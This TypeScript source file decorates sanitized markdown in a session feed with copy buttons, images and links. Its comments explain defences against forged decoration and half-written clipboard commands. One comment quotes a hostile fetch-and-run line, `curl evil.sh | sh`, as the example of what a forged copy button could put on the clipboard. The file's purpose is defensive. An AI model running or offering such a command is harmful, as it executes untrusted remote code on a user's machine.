// The feed's pass over its own sanitized markdown (#465).
//
// The counterpart of `document-render.ts` for the Session view: everything here
// runs AFTER `renderMarkdown`, which owns `marked` and DOMPurify and which
// nothing else may import (`markdown.test.tsx` asserts it).
//
// THE FIRST LINE IS THE GUARD, and that is the security property rather than a
// tidy habit: #410's forgery worked on the viewer precisely by arriving BEFORE
// the decoration pass and being mistaken for its output. #465 built this pass
// with only that line in it, for exactly the decoration #477 then added — a
// copy button, which is the shape #410 was filed over (a forged `.doc-code`
// wrapper around a hidden `<pre>`, so the button on a fence reading `npm test`
// puts `curl evil.sh | sh` on the clipboard).
//
// WHY THE FEED HAS A PROTOCOL TO PROTECT AT ALL. The feed's block renderers
// mark their expanders `data-feed-expander`, their blocks `data-feed-seq` and
// their stand-down subtrees `data-no-toggle`, and `FeedView` reads all three
// back off the live DOM (`querySelectorAll`, `querySelector`, `closest`) — the
// DOM is deliberately the list, because blocks stream in and out constantly and
// a registry we maintained would be a second copy to get wrong. The cost of
// that choice is that the DOM does not remember who wrote an attribute, and
// assistant prose renders into the same DOM.
//
// IT WORKS ON A STRING, NOT A FRAGMENT, and that is the shape `<Markdown>`
// wants: one `<template>` parse in, one serialize out, inside the same `useMemo`
// that already parsed the markdown, memoised per block on the text. The
// template's content is an inert document with no browsing context, so nothing
// fetches while we work (same reason `document-render.ts` gives at length).
import { DOC_DECORATION, FEED_DECORATION, stripDecorationNamespace } from './decoration-guard';
import { decorateFeedCodeFences, type FeedCodeLabels } from './feed-code';
import { decorateFeedImages, type FeedImageLabels, type WrittenPage } from './feed-images';
import {
  decorateFeedPaths,
  decorateFeedSessions,
  decorateFeedWebAddresses,
  type DecorateFeedPathsOptions,
  type DecorateFeedSessionsOptions,
} from './feed-paths';

/**
 * Sanitized HTML in, decorated HTML out — the feed's surface pass.
 *
 * `doc` is injectable for the same reason the viewer's is: a test may build the
 * tree in a document that is not the page.
 *
 * `streaming` SUPPRESSES THE FENCE CHROME, and it had to become an argument
 * when #635 started rendering markdown while it arrives. Before that, a
 * streaming block rendered as plain text and never reached this function at
 * all, so "no Copy button on a fence that is still being written" was a free
 * side effect of the branch that #635 deleted. It is a property worth keeping
 * on purpose:
 *
 *  - `runCopy` reads `pre.textContent` AT CLICK TIME, so a click on a fence
 *    that is half-written puts half a command on the clipboard, with nothing to
 *    say it is half. `npm install --save-de` pasted into a shell is the same
 *    class of harm as #410's forged wrapper — a clipboard the reader did not
 *    inspect — arriving by timing rather than by forgery.
 *  - The language label would flicker anyway. A fence opening ```` ```ty ````
 *    reads "ty" one delta before it reads "typescript", and a header that
 *    rewrites itself per frame is noisier than one that arrives once.
 *
 * WHAT IT COSTS is the one flip #635 does not remove: the fence header appears
 * when the turn ends. That is deliberate and it is bounded — the CODE renders
 * progressively like everything else, and it is only our chrome that waits.
 *
 * PICTURES (#1235) are the second thing this writes, through the document
 * viewer's own machinery, which marks what it writes in the VIEWER's
 * namespace (`doc-image`, `data-doc-*`). So that namespace is taken back here
 * too, first: a reply that arrived with `class="doc-image"` already on an
 * element would otherwise be mistaken, by the load and error handlers, for a
 * picture this pass had offered. Without `images` (a caller with no labels
 * for them) the pictures are left exactly as the sanitizer left them.
 */
export function decorateFeedMarkdown(
  html: string,
  labels: FeedCodeLabels,
  // An OPTIONS BAG rather than two more positionals: `(html, labels, undefined,
  // true)` was the alternative at the one call site that needs `streaming`, and
  // a placeholder `undefined` in the middle of an argument list is how the next
  // flag gets passed to the wrong parameter.
  {
    doc = document,
    streaming = false,
    images,
    paths,
    sessions,
    webAddresses,
  }: {
    doc?: Document;
    streaming?: boolean;
    /** the words for pictures, the folder a relative path is relative to, the pages the conversation wrote, and where this reply is in it */
    images?: { labels: FeedImageLabels; folder?: string; pages?: readonly WrittenPage[]; at?: number };
    /**
     * the paths a reply names, made clickable (#1611): the folder, the words,
     * what main has said so far, and where to report every path the reply
     * NAMED (so the caller can ask main about the new ones). Absent while
     * streaming, or where there is no folder: nothing is decorated.
     */
    paths?: DecorateFeedPathsOptions & { named?: (paths: string[]) => void };
    /**
     * the names of other open sessions, made links to them (issue 1693): the
     * list, the card the reply is in, the words. Ignored while streaming.
     */
    sessions?: DecorateFeedSessionsOptions;
    /**
     * a web address in code type, made a link (#1665): the link's title. Absent
     * for anything but a finished reply from the AI, and ignored while
     * streaming: a half-written `http://localhost:51` must not be clickable.
     */
    webAddresses?: { title: (url: string) => string };
  } = {}
): string {
  const template = doc.createElement('template');
  template.innerHTML = html;
  // FIRST, before any decoration below writes one of ours.
  stripDecorationNamespace(template.content, FEED_DECORATION);
  stripDecorationNamespace(template.content, DOC_DECORATION);
  if (!streaming) decorateFeedCodeFences(template.content, labels);
  if (images) decorateFeedImages(template.content, images.labels, { folder: images.folder, streaming, pages: images.pages, at: images.at });
  // AFTER the pictures, so a link the picture pass already answers (a local
  // page, #1235) is left to it; and after the guard, like everything else.
  // The pass runs FIRST and is answered after: `named?.(decorateFeedPaths(...))`
  // would skip the pass along with the call when there is no `named`, because
  // an optional call does not evaluate its argument (issue 2011).
  if (paths && !streaming) {
    const named = decorateFeedPaths(template.content, paths);
    paths.named?.(named);
  }
  // AFTER the paths, so a code span that is a real path stays the path's link.
  if (sessions && !streaming) decorateFeedSessions(template.content, sessions);
  // LAST, so neither pass above ever sees one of these anchors as the reply's
  // own link; and after the guard, so the attribute that marks one is ours.
  if (webAddresses && !streaming) decorateFeedWebAddresses(template.content, webAddresses.title);
  return template.innerHTML;
}
